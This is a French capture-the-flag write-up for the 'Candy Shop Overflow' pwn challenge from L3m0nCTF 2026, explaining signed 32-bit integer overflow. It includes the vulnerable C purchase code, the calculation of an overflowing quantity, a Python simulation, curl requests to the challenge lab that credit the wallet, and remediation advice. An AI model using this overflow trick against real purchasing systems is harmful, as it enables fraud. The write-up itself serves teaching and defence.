---
title: "Candy Shop Overflow"
platform: "L3m0nCTF 2026"
category: "pwn"
difficulty: "Easy"
os: "—"
date: 2026-12-01
author: "kadohack12"
author_github: "kadohack12"
tags: [l3m0nctf-2026, pwn, beginner]
status: published
---

# Candy Shop Overflow

| | |
|---|---|
| **Catégorie** | Binary Exploitation (pwn) |
| **Difficulté** | Easy |
| **Points** | 100 |
| **Tags** | Integer types, Signed vs unsigned, Two's complement, Integer overflow |
| **Lien** | https://beginner.l3m0nctf.xyz/c/candy-shop |
| **Drapeau** | `L3m0n{...}` |

---

## 1. Énoncé

> Vous avez 100 pièces. Le drapeau coûte un million. La caisse enregistreuse
> calcule en mathématiques 32 bits.

Menu :

| # | Article | Prix |
|---|---|---|
| 1 | Lollipop | 10 |
| 2 | Gummy Bears | 25 |
| 3 | Jawbreaker | 50 |
| 4 | The Golden Flag Bar | 1 000 000 |

## 2. Concept : l'overflow d'entier

Un `int` C fait **32 bits** : il ne peut pas grandir pour contenir un nombre plus
grand. La plage d'un `int` signé est :

```
-2 147 483 648  …  2 147 483 647   (INT_MIN … INT_MAX)
```

Quand le résultat dépasse `INT_MAX`, les bits « en trop » sont perdus et le
nombre **revient de l'autre côté** (comme un compteur kilométrique) :

```
2 147 483 647 + 1  →  -2 147 483 648
```

En 32 bits, le résultat est réduit modulo `2^32 = 4 294 967 296`. Si le résultat
modulo `2^32` est ≥ `2^31`, on soustrait `2^32` pour l'interpréter en signé.

### Le bug

```c
long long wallet = 100;
int qty = read_number();
if (qty <= 0) { puts("Nice try!"); continue; }   // bloque les quantités négatives

int total = price * qty;      // ← multiplication 32 bits qui peut déborder
if (total > wallet) { puts("Not enough coins!"); continue; }

wallet -= total;              // si total est négatif, on AJOUTE des coins !
```

La vérification `qty <= 0` empêche de saisir une quantité négative, mais si
`price × qty` déborde, `total` devient **négatif** sans que l'utilisateur ait
tapé de nombre négatif. Un total négatif passe `total > wallet`, puis
`wallet -= total` **crédite** le portefeuille.

## 3. Résolution

### 3.1 Calculer la quantité qui déborde

On prend le Lollipop à **10** pièces. Il faut :

```
10 × qty ≥ 2^31 = 2 147 483 648
qty ≥ 214 748 364,8   →   qty = 214 748 365
```

Vérification :

```
10 × 214 748 365 = 2 147 483 650
2 147 483 650 − 4 294 967 296 = −2 147 483 646   (int32 négatif)
```

Portefeuille après l'achat :

```
wallet = 100 − (−2 147 483 646) = 2 147 483 746   🤑
```

### 3.2 Acheter le drapeau

Avec ~2,147 milliards de pièces, on achète la Golden Flag Bar à 1 000 000 :

```
item = 4, qty = 1
```

### 3.3 Simulation Python

```python
def int32(n):
    n &= 0xFFFFFFFF
    return n - 2**32 if n >= 2**31 else n

price, qty = 10, 214748365
total = int32(price * qty)
print(total)                 # -2147483646
print(100 - total)           # 2147483746
```

### 3.4 Via le lab en ligne

Le lab utilise une session (cookie). On fait un `reset`, puis les deux achats :

```bash
# Étape 1 : overflow
curl -c jar -b jar -X POST https://beginner.l3m0nctf.xyz/lab/pwn/candy \
     --data "item=1&qty=214748365&action=buy"

# Étape 2 : achat du drapeau
curl -c jar -b jar -X POST https://beginner.l3m0nctf.xyz/lab/pwn/candy \
     --data "item=4&qty=1&action=buy"
```

Transcription (voir `lab_transcript.txt`) :

```
=== STEP 1 ===
int total = 10 * 214748365 = -2147483646   ⚠ overflowed!
Bought 214748365 × Lollipop. Wallet is now 2147483746.

=== STEP 2 ===
int total = 1000000 * 1 = 1000000
🏆 The Golden Flag Bar is yours!
Unwrapping it reveals: L3m0n{...}
```

Le script `solve.py` automatise tout (session + reset + achats +
extraction du drapeau) :

```
$ python3 solve.py
[1] achat qui deborde : True
[2] flag : L3m0n{...}
```

### 3.5 Vérification du format

```
L3m0n{...}
         └────────── 32 hex ──────────┘
```

## 4. Drapeau

```
L3m0n{...}
```

## 5. Ce qu'il faut retenir

- Un entier de taille fixe **déborde** : le résultat est réduit modulo `2^bits`.
- En signé 32 bits, dépasser `INT_MAX` fait basculer vers une valeur très
  négative (complément à deux).
- Une validation sur l'entrée (`qty > 0`) ne protège pas si le **calcul
  intermédiaire** déborde.
- `wallet -= total` avec un `total` négatif revient à **ajouter** de l'argent.

## 6. Remédiation

- Calculer en 64 bits (`long long`) ou vérifier avant de multiplier :
  ```c
  if (qty > INT_MAX / price) { /* refuser */ }
  ```
- Utiliser des types non signés quand c'est pertinent, et valider les bornes.
- Utiliser des bibliothèques d'arithmétique sûre (ex. `__builtin_mul_overflow`).
- Ne jamais faire confiance à un total calculé sans contrôle de débordement.
